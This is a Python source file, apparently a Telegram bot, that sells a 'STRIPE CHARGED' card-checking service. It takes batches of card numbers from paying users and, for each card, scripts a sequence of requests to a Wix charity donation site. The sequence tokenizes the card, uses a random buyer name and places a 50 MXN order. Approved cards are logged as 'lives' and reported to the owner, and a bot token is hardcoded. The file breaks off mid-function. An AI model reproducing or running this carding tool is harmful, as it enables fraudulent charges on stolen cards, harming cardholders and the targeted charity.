#!/usr/bin/env python3
from datetime import datetime
import json
import os
import queue
import re
import sys
import threading
import time
import uuid
import requests
from telebot import apihelper, TeleBot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

# Activar reintentos automáticos en fallas de red de Telegram
apihelper.RETRY_ON_ERROR = True

# Detectar ruta (Railway o Local)
if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

# =========================================================
# CONFIGURACIÓN DESDE VARIABLES DE ENTORNO (RAILWAY)
# =========================================================
TOKEN = os.getenv("TOKEN", "8675812269:AAF9P9E2c0t4DJduomENz4uaOXtOqHtHnT0")
PROPIETARIO_ID_ENV = os.getenv("PROPIETARIO_ID", "5504611412")
try:
    PROPIETARIO_ID = int(PROPIETARIO_ID_ENV)
except ValueError:
    PROPIETARIO_ID = 5504611412

bot = TeleBot(TOKEN)

# Estado global del bot
estado = {
    "en_progreso": False,
    "detener": False,
    "total": 0,
    "procesados": 0,
    "exitosos": 0,
    "fallidos": 0,
    "lista_exitos": [],
    "lista_fallos": [],
    "usuario_actual": "Anónimo",
    "chat_id_actual": None,
    "user_id_actual": None
}
estado_lock = threading.Lock()
cola_tareas = queue.Queue()
usuarios_espera_alerta = set()
espera_lock = threading.Lock()

# Contadores globales
contador_fail = 0
contador_success = 0
contador_expiradas = 0

# =========================================================
# RUTAS PERSISTENTES (VOLUMEN DE RAILWAY)
# =========================================================
DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

ARCHIVO_CLIENTES = os.path.join(DATA_DIR, "clientes.txt")
LIVES_FILE = os.path.join(DATA_DIR, "lives.txt")
FAIL_FILE = os.path.join(DATA_DIR, "fail.txt")

creditos_lock = threading.Lock()

COSTO_SUCCESS = 5.0
COSTO_FAIL = 0.5
CREDITOS_INICIALES = 40.0  # 🎁 Créditos gratis para nuevos usuarios


def formatear_saldo(valor):
    """Formatea el saldo mostrando decimales solo si existen (ej. 39.5 o 40)."""
    if valor is None:
        return "0"
    val_float = round(float(valor), 2)
    return int(val_float) if val_float.is_integer() else val_float


def parse_lr(source, left, right):
    """Emula la función PARSE LR de OpenBullet / SilverBullet."""
    try:
        start = source.index(left) + len(left)
        end = source.index(right, start)
        return source[start:end]
    except ValueError:
        return ""


def parse_json_key(data, target_key):
    """Emula la función PARSE JSON recursiva por clave."""
    if isinstance(data, dict):
        if target_key in data:
            return data[target_key]
        for v in data.values():
            res = parse_json_key(v, target_key)
            if res is not None:
                return res
    elif isinstance(data, list):
        for item in data:
            res = parse_json_key(item, target_key)
            if res is not None:
                return res
    return None


def notificar_propietario(mensaje):
    """Envía un mensaje de log/reporte al propietario."""
    try:
        bot.send_message(PROPIETARIO_ID, mensaje, parse_mode="HTML")
    except Exception as e:
        print(f"Error al notificar al propietario: {e}")


def cargar_clientes():
    clientes = {}
    if not os.path.exists(ARCHIVO_CLIENTES):
        return clientes
    with open(ARCHIVO_CLIENTES, "r", encoding="utf-8") as f:
        for linea in f:
            linea = linea.strip()
            if not linea or linea.startswith("#"):
                continue
            partes = [p.strip() for p in linea.split(",")]
            if len(partes) >= 3:
                uid, uname, creds = partes[:3]
                try:
                    clientes[uid] = {"username": uname, "creditos": round(float(creds), 2)}
                except ValueError:
                    pass
    return clientes


def guardar_clientes(clientes):
    with open(ARCHIVO_CLIENTES, "w", encoding="utf-8") as f:
        for uid, data in clientes.items():
            saldo_guardar = formatear_saldo(data["creditos"])
            f.write(f"{uid},{data['username']},{saldo_guardar}\n")


def obtener_saldo(user_id):
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            return clientes[user_str]["creditos"]
        return None


def registrar_usuario(user_id, username):
    """Registra al usuario y le otorga 40 créditos gratis si es su primera vez."""
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        clean_uname = (username or "anonimo").lstrip("@")
        
        if user_str in clientes:
            if clientes[user_str]["username"] != clean_uname:
                clientes[user_str]["username"] = clean_uname
                guardar_clientes(clientes)
            return False, clientes[user_str]["creditos"]
        
        clientes[user_str] = {"username": clean_uname, "creditos": CREDITOS_INICIALES}
        guardar_clientes(clientes)

        notificar_propietario(
            f"👤 <b>NUEVO REGISTRO EN EL BOT (+{formatear_saldo(CREDITOS_INICIALES)} CRÉDITOS)</b>\n"
            f"• <b>Usuario:</b> @{clean_uname}\n"
            f"• <b>ID:</b> <code>{user_id}</code>\n"
            f"• <b>Bono otorgado:</b> {formatear_saldo(CREDITOS_INICIALES)} créditos gratis"
        )
        return True, CREDITOS_INICIALES


def modificar_creditos_por_identificador(identificador, cantidad):
    """Permite sumar o restar créditos buscando por ID o Username."""
    with creditos_lock:
        clientes = cargar_clientes()
        id_buscado = str(identificador).strip().lstrip("@")
        
        user_key = None
        if id_buscado in clientes:
            user_key = id_buscado
        else:
            for uid, data in clientes.items():
                if data["username"].lower() == id_buscado.lower():
                    user_key = uid
                    break
        
        if not user_key:
            return False, "Usuario no encontrado en la base de datos."
        
        clientes[user_key]["creditos"] = round(clientes[user_key]["creditos"] + cantidad, 2)
        if clientes[user_key]["creditos"] < 0:
            clientes[user_key]["creditos"] = 0.0
            
        nuevo_saldo = clientes[user_key]["creditos"]
        guardar_clientes(clientes)
        return True, (user_key, clientes[user_key]["username"], nuevo_saldo)


def cobrar_creditos_por_resultado(user_id, es_exito):
    costo = COSTO_SUCCESS if es_exito else COSTO_FAIL
    if costo == 0:
        return obtener_saldo(user_id) or 0, 0

    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            clientes[user_str]["creditos"] = round(
                max(0.0, clientes[user_str]["creditos"] - costo), 2
            )
            nuevo_saldo = clientes[user_str]["creditos"]
            guardar_clientes(clientes)
            return nuevo_saldo, costo
        return 0, costo


def validar_tarjeta(cc, mes, anio, cvv):
    if not (cc.isdigit() and len(cc) in [15, 16]):
        return False, "FORMATO_INVALIDO_CC"
    if not (mes.isdigit() and 1 <= int(mes) <= 12):
        return False, "FORMATO_INVALIDO_MES"
    if len(anio) == 2:
        anio_4 = f"20{anio}"
    elif len(anio) == 4:
        anio_4 = anio
    else:
        return False, "FORMATO_INVALIDO_ANIO"
    if not (cvv.isdigit() and len(cvv) in [3, 4]):
        return False, "FORMATO_INVALIDO_CVV"

    ahora = datetime.now()
    anio_int = int(anio_4)
    mes_int = int(mes)

    if anio_int < ahora.year or (anio_int == ahora.year and mes_int < ahora.month):
        return False, "EXPIRADA"

    return True, anio_4


def notificar_usuarios_en_espera():
    with espera_lock:
        if not usuarios_espera_alerta:
            return
        for u_id in list(usuarios_espera_alerta):
            try:
                bot.send_message(
                    u_id, 
                    "🔔 <b>¡El sistema ya está libre!</b>\n✨ Ya puedes enviar tu nuevo lote de tarjetas en <b>STRIPE CHARGED</b>.", 
                    parse_mode="HTML"
                )
            except Exception:
                pass
        usuarios_espera_alerta.clear()


def obtener_menu_principal():
    markup = InlineKeyboardMarkup()
    btn_check = InlineKeyboardButton("⚡ STRIPE CHARGED ($50 MXN)", callback_data="btn_check_ccs")
    btn_saldo = InlineKeyboardButton("💰 Mis Créditos", callback_data="btn_saldo")
    btn_instrucciones = InlineKeyboardButton("📖 Instrucciones & Tarifas", callback_data="btn_instrucciones")
    btn_formato = InlineKeyboardButton("📌 Formato Correcto", url="https://t.me/filtro_carbon_bot")
    btn_comprar = InlineKeyboardButton("🛒 Comprar Créditos", url="https://t.me/Juanper33z")
    btn_grupo = InlineKeyboardButton("📢 Mi Grupo", url="https://t.me/+kIN_CgyaWP5lZDUx")

    markup.row(btn_check)
    markup.row(btn_saldo, btn_instrucciones)
    markup.row(btn_formato, btn_comprar)
    markup.row(btn_grupo)
    return markup


def generar_resumen_proceso(user_id=None):
    saldo_actual = formatear_saldo(obtener_saldo(user_id)) if user_id else "N/A"
    resumen = (
        "📊 <b>RESUMEN DEL PROCESO — STRIPE CHARGED</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 <b>Total procesadas:</b> <code>{estado['procesados']}/{estado['total']}</code>\n"
        f"✅ <b>SUCCESS ($50 MXN):</b> <code>{estado['exitosos']}</code>\n"
        f"❌ <b>FAIL:</b> <code>{estado['fallidos']}</code>\n"
        f"⏳ <b>EXPIRADAS:</b> <code>{contador_expiradas}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"💰 <b>Saldo disponible:</b> <code>{saldo_actual}</code> créditos\n"
        f"👑 <b>Creador:</b> @juanper33z\n"
    )
    return resumen


def generar_informe_propietario():
    saldo_usuario = formatear_saldo(obtener_saldo(estado["user_id_actual"])) if estado["user_id_actual"] else "N/A"
    
    informe = f"🏁 <b>REPORTE DE LOTE — STRIPE CHARGED</b>\n"
    informe += f"👤 <b>Usuario:</b> @{estado['usuario_actual']} (<code>{estado['user_id_actual']}</code>)\n"
    informe += f"💰 <b>Saldo restante:</b> {saldo_usuario} cr.\n"
    informe += f"📊 <b>Totales:</b> {estado['procesados']}/{estado['total']} (✅ {estado['exitosos']} | ❌ {estado['fallidos']})\n\n"

    informe += "🟢 <b>ÉXITOS (LIVES - CARGO $50 MXN):</b>\n"
    if estado["lista_exitos"]:
        for item in estado["lista_exitos"]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
    else:
        informe += "<i>Ninguna tarjeta aprobada.</i>\n"

    informe += "\n🔴 <b>FALLOS (FAILS):</b>\n"
    if estado["lista_fallos"]:
        for item in estado["lista_fallos"][:25]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
        if len(estado["lista_fallos"]) > 25:
            informe += f"<i>...y {len(estado['lista_fallos']) - 25} fallos más.</i>\n"
    else:
        informe += "<i>Sin fallos registrados.</i>\n"

    return informe


def solicitar_datos_ccs(chat_id, user_id):
    saldo = obtener_saldo(user_id)
    if saldo is None:
        bot.send_message(chat_id, "❌ No estás registrado. Escribe /start primero.")
        return

    minimo_necesario = max(COSTO_SUCCESS, COSTO_FAIL)
    if saldo < minimo_necesario:
        bot.send_message(
            chat_id,
            f"⛔ <b>Saldo insuficiente para iniciar</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>Tu saldo actual:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
            f"⚠️ <b>Mínimo requerido:</b> <code>{formatear_saldo(minimo_necesario)}</code> créditos\n\n"
            f"💬 Contacta a @juanper33z para recargar tus créditos.",
            parse_mode="HTML",
        )
        return

    with estado_lock:
        if estado["en_progreso"]:
            markup_aviso = InlineKeyboardMarkup()
            markup_aviso.add(InlineKeyboardButton("🔔 Avisarme cuando esté libre", callback_data="btn_avisar"))
            bot.send_message(
                chat_id,
                "⚠️ <b>Gate Ocupado</b>\nYa hay un lote procesándose en este momento. ¿Deseas recibir una alerta en cuanto quede libre?",
                reply_markup=markup_aviso,
                parse_mode="HTML"
            )
            return

    msg = bot.send_message(
        chat_id,
        f"⚡ <b>GATE: STRIPE CHARGED ($50 MXN)</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"💳 <b>Saldo disponible:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
        f"✅ <b>Costo por SUCCESS:</b> <code>{formatear_saldo(COSTO_SUCCESS)}</code> créditos\n"
        f"❌ <b>Costo por FAIL:</b> <code>{COSTO_FAIL}</code> créditos\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        "📥 Envía tus tarjetas en formato <code>CC|MM|AAAA|CVV</code> o sube un archivo <code>.txt</code>:\n"
        "<i>(Si tu lista está desordenada, puedes limpiarla con @filtro_carbon_bot)</i>",
        parse_mode="HTML",
    )
    bot.register_next_step_handler(msg, recibir_datos_lote)


def procesar_tarjeta_api(linea_cc):
    """Traducción exacta de la lógica, requests, headers y payloads del archivo .loli."""
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = int(cc_partes[1])
        yyyy = int(cc_partes[2])
        ccv = cc_partes[3]
    except (IndexError, ValueError):
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()

    try:
        # 1. #get_token
        r1 = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        tokencart = parse_lr(r1.text, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = parse_lr(r1.text, '"intId":27,"accessToken":"', '"},"')

        # 2. #GET_TOKEN_FINAL
        r2 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            data='{"cartId":"8b68ca0b-0467-4859-9d7a-4911045c239c"}',
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            price_verification_token = parse_json_key(r2.json(), "priceVerificationToken") or ""
        except Exception:
            price_verification_token = ""

        # 3. #GEN_TOKEN_CC
        payload_r3 = f'{{"cvv":"{ccv}","creditCard":{{"number":"{cc}","expiration":{{"month":{mm},"year":{yyyy}}},"additionalInformation":{{"holderName":"juan perez lopez"}},"billingAddress":{{}}}}}}'
        r3 = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            data=payload_r3,
            headers={
                "Host": "cashier-pci.wixapps.net",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://cashier-pci.wixapps.net",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
                "Connection": "keep-alive"
            },
            timeout=20
        )

        # KEYCHECK tras #GEN_TOKEN_CC
        if '{"message":"Unexpected Payments exception","details":{}}' in r3.text or '{"message":"Could not parse JSON","details":{}}' in r3.text:
            msg_fail = "Unexpected Payments exception / Could not parse JSON"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        if '{"token":{"token":"' not in r3.text:
            msg_fail = r3.text[:120] if r3.text else "Error al tokenizar tarjeta"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        token = parse_lr(r3.text, '{"token":{"token":"', '","')

        # 4. #idd2 & #get_visitor_id
        idd2 = str(uuid.uuid4())
        r4 = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            visitor_id2 = parse_json_key(r4.json(), "visitorId") or ""
        except Exception:
            visitor_id2 = ""

        # 5. #GET_NAME
        r5 = session.get(
            "https://randomuser.me/api/?nat=es",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            r5_json = r5.json()
            first = parse_json_key(r5_json, "first") or ""
            last = parse_json_key(r5_json, "last") or ""
        except Exception:
            first, last = "", ""

        # 6. #TOKEN_V2
        payload_r6 = f'{{"details":{{"paymentMethod":"creditCard","billingAddress":{{}},"redirectTarget":"EMBEDDED","installments":1,"card":{{"numberToken":"{token}","securityCodeToken":"{token}","holderName":"edgar lopez","expiryMonth":{mm},"expiryYear":{yyyy}}},"buyerInfo":{{"buyerId":"{visitor_id2}","buyerLanguage":"es"}},"clientInfo":{{"deviceFingerprint":"1fffc3f1c05eca4eb6255ae6ff1d3873"}}}}}}'
        r6 = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            data=payload_r6,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%2257b37c76-d128-476c-9949-f375e9a198d1%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/checkout?checkoutId=d3ee52e4-2725-4979-9674-d475eadaaf52&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            details_id = parse_json_key(r6.json(), "detailsId") or ""
        except Exception:
            details_id = ""

        # 7. #CARRO_TOKEN
        payload_r7 = '{"cart":{"settings":{"lockGiftCard":true,"lockCouponCode":true},"source":{"channelType":"OTHER_PLATFORM"}},"catalogItems":[{"catalogReference":{"appId":"333b456e-dd48-4d6b-b32b-9fd48d74e163","catalogItemId":"2c882aa1-c6c2-4e62-b524-c300209c357f","options":{"amount":50,"frequency":"ONE_TIME"}},"quantity":1}]}'
        r7 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            data=payload_r7,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Authorization": tokencart,
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        carrotok = parse_lr(r7.text, '{"id":"', '","createdDate"')

        # 8. #TESTEAR_CC
        payload_r8 = f'{{"cartId":"{carrotok}","priceVerificationToken":"{price_verification_token}","paymentToken":"{details_id}","redirectUrls":{{"errorUrl":"https://www.eorg/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error","cancelUrl":"https://www.ecopil.org/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel","successUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f","pendingUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"}},"savePaymentMethod":false,"delayCapture":false}}'
        r8 = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carrotok}/place-order",
            data=payload_r8,
            headers={
                "Host": "www.ecopil.org",
                "X-Time-Budget": "30000",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=30
        )

        # Capturas #description y #completed
        description = None
        completed = None
        try:
            r8_json = r8.json()
            description = parse_json_key(r8_json, "description")
            completed = parse_json_key(r8_json, "completed")
        except Exception:
            pass

        # KEYCHECK final
        if 'description":"Invalid payment status: DECLINED"' in r8.text:
            msg_res = str(description) if description else "Invalid payment status: DECLINED"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return False, msg_res

        if '"completed":true}' in r8.text or "paymentResponseToken" in r8.text:
            msg_res = f"completed={completed}" if completed is not None else "Approved (paymentResponseToken)"
            if description:
                msg_res += f" | {description}"
            with open(LIVES_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return True, msg_res

        # Respuesta no esperada / otro rechazo
        msg_res = str(description) if description else (r8.text[:120] if r8.text else "Declined / Respuesta desconocida")
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {msg_res}\n")
        return False, msg_res

    except Exception as e:
        err_msg = f"Error en petición: {e}"
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg


def worker_principal():
    while True:
        if estado["detener"]:
            time.sleep(0.5)
            continue

        if cola_tareas.empty():
            time.sleep(10)
            continue

        tarea = cola_tareas.get()
        try:
            chat_id = tarea.get("chat_id")
            user_id = tarea.get("user_id")
            linea_cc = tarea.get("linea_cc")

            if user_id:
                saldo_actual = obtener_saldo(user_id)
                minimo_req = max(COSTO_SUCCESS, COSTO_FAIL)
                if saldo_actual is None or saldo_actual < minimo_req:
                    with estado_lock:
                        estado["en_progreso"] = False
                    bot.send_message(
                        chat_id, 
                        f"⛔ <b>Proceso detenido por saldo insuficiente</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"💰 <b>Saldo actual:</b> <code>{formatear_saldo(saldo_actual)}</code> créditos\n"
                        f"⚠️ <b>Mínimo necesario:</b> <code>{formatear_saldo(minimo_req)}</code> créditos\n"
                        f"👑 Contacta a @juanper33z para recargar.", 
                        parse_mode="HTML"
                    )
                    break

            exito, mensaje_resultado = procesar_tarjeta_api(linea_cc)

            if user_id:
                cobrar_creditos_por_resultado(user_id, exito)

            with estado_lock:
                estado["procesados"] += 1
                if exito:
                    estado["exitosos"] += 1
                    estado["lista_exitos"].append({"cc": linea_cc, "msg": mensaje_resultado})
                else:
                    estado["fallidos"] += 1
                    estado["lista_fallos"].append({"cc": linea_cc, "msg": mensaje_resultado})

            # Notificación en tiempo real para el cliente (tanto Success como Fail)
            notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_resultado)

            with estado_lock:
                if estado["procesados"] >= estado["total"] or estado["detener"]:
                    estado["en_progreso"] = False
                    if estado["procesados"] >= estado["total"]:
                        resumen_final = generar_resumen_proceso(user_id)
                        bot.send_message(
                            chat_id, 
                            "🏁 <b>¡Proceso completado con éxito!</b>\n\n" + resumen_final, 
                            parse_mode="HTML"
                        )
                        notificar_propietario(generar_informe_propietario())
                        notificar_usuarios_en_espera()

        except Exception as e:
            print(f"Error en worker HTTP: {e}")
        finally:
            cola_tareas.task_done()
        
        time.sleep(1)


def notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_detectado):
    if not chat_id:
        return

    if exito:
        mensaje = (
            f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"STATUS: <b>SUCCESS✅</b>\n"
            f"💳 <code>{linea_cc}</code>\n"
            f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
            f"💵 <b>Cargo:</b> Se realizó un cargo exitoso de <b>$50 MXN</b> ✅\n"
            f"💎 <b>Costo:</b> -{formatear_saldo(COSTO_SUCCESS)} créditos\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👑 <b>Creador:</b> @juanper33z"
        )
    else:
        mensaje = (
            f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"STATUS: <b>FAIL❌</b>\n"
            f"💳 <code>{linea_cc}</code>\n"
            f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
            f"🚫 <b>Estado de cargo:</b> El cargo de <b>$50 MXN</b> no se pudo procesar ❌\n"
            f"💎 <b>Costo:</b> -{COSTO_FAIL} créditos\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👑 <b>Propietario:</b> @juanper33z"
        )

    try:
        bot.send_message(chat_id, mensaje, parse_mode="HTML")
    except Exception:
        pass


def recibir_datos_lote(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    username = message.from_user.username or "Anonimo"
    texto_entrada = ""

    if message.document:
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            texto_entrada = downloaded_file.decode("utf-8", errors="ignore")
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error al leer el archivo: {e}")
            return
    elif message.text:
        texto_entrada = message.text

    if not texto_entrada.strip():
        bot.send_message(chat_id, "⚠️ No se recibió texto válido.")
        return

